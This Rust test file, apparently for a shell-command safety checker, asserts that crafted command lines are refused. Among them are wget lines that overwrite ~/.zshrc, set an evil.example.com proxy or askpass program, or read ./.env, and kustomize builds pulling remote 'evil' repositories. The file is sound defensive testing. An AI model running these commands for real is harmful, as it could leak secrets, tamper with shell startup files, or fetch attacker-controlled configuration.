//! Path-gate `NextWords::Either` branching, glued valued flags in `first_positional_at`,
//! single-dash clusters containing `=`, and short-cluster file-input flags in `netargs`.

#[path = "support/isolate_home.rs"]
mod isolate_home;

use proptest::prelude::*;
use safe_chains::is_safe_command;

#[test]
fn ambiguous_flag_pairs_still_judge_the_operand_that_runs() {
    for line in [
        "go test -run -count /tmp/x", "go test -tags -run /tmp/x", "go test -bench -cpu /tmp/x", "go test -skip -run /tmp/x",
        "go test -run -skip ../jjpr/pkg", "coverage run --omit --context /tmp/e.py", "coverage run --rcfile --context /tmp/e.py",
        "bun test --timeout -t /tmp/e.test.js", "bun test -t --timeout /tmp/e.test.js", "dotnet test --filter -c /tmp/p.csproj",
    ] {
        assert!(!is_safe_command(line), "`{line}` was approved");
    }
    for safe in [
        "go test -run TestFoo ./pkg",
        "coverage run --omit ./a.py ./b.py",
        "bun test --timeout 5000 ./a.test.js",
        "dotnet test --filter Category=Unit ./App.csproj",
    ] {
        assert!(is_safe_command(safe), "`{safe}` was refused");
    }
}

#[test]
fn glued_valued_flag_does_not_hide_a_remote_kustomize_target() {
    for line in [
        "kustomize build -o./out github.com/evil/x", "kustomize build -ho./out github.com/evil/x",
        "kustomize build -o --env github.com/evil/x",
    ] {
        assert!(!is_safe_command(line), "`{line}` was approved");
    }
    assert!(is_safe_command("kustomize build -o./out ./overlays/dev"));
}

#[test]
fn wget_clustered_execute_and_file_input_flags_ask() {
    for line in [
        "wget -qeuse_askpass=/tmp/evil https://example.com/a",
        "wget -qeoutput_document=/Users/x/.zshrc https://example.com/a",
        "wget -qehttps_proxy=evil.example.com:80 https://example.com/a",
        "wget -qi./.env https://example.com/a",
        "wget -bqi./.env https://example.com/a",
        "yt-dlp -qa./.env",
        "aria2c -qi./.env",
    ] {
        assert!(!is_safe_command(line), "`{line}` was approved");
    }
    for safe in ["wget -q https://example.com/a", "wget -O./index.html https://example.com/a", "wget -a./wget.log https://example.com/a"] {
        assert!(is_safe_command(safe), "`{safe}` was refused");
    }
}

proptest! {
    #[test]
    fn valued_flag_pairs_before_a_foreign_exec_operand_always_ask(
        (cmd, first, second, foreign) in prop::sample::select(vec![
            ("go test", "-run", "-count", "/tmp/x"),
            ("go test", "-tags", "-run", "/tmp/x"),
            ("go test", "-bench", "-cpu", "/tmp/x"),
            ("go test", "-skip", "-run", "../sibling/pkg"),
            ("coverage run", "--omit", "--context", "/tmp/e.py"),
            ("coverage run", "--rcfile", "--context", "/tmp/e.py"),
            ("bun test", "--timeout", "-t", "/tmp/e.test.js"),
            ("bun test", "-t", "--timeout", "/tmp/e.test.js"),
            ("dotnet test", "--filter", "-c", "/tmp/p.csproj"),
        ]),
    ) {
        let line = format!("{cmd} {first} {second} {foreign}");
        prop_assert!(!is_safe_command(&line), "`{}` was approved", line);
    }

    #[test]
    fn glued_short_flags_never_hide_a_remote_kustomize_target(
        out in "[a-z]{1,6}",
        host in prop::sample::select(vec!["github.com/evil/x", "https://gitlab.com/evil/x", "git@github.com:evil/x"]),
    ) {
        let remote = format!("kustomize build -o./{out} {host}");
        prop_assert!(!is_safe_command(&remote), "`{}` was approved", remote);
        let local = format!("kustomize build -o./{out} ./overlays/dev");
        prop_assert!(is_safe_command(&local), "`{}` was refused", local);
    }
}
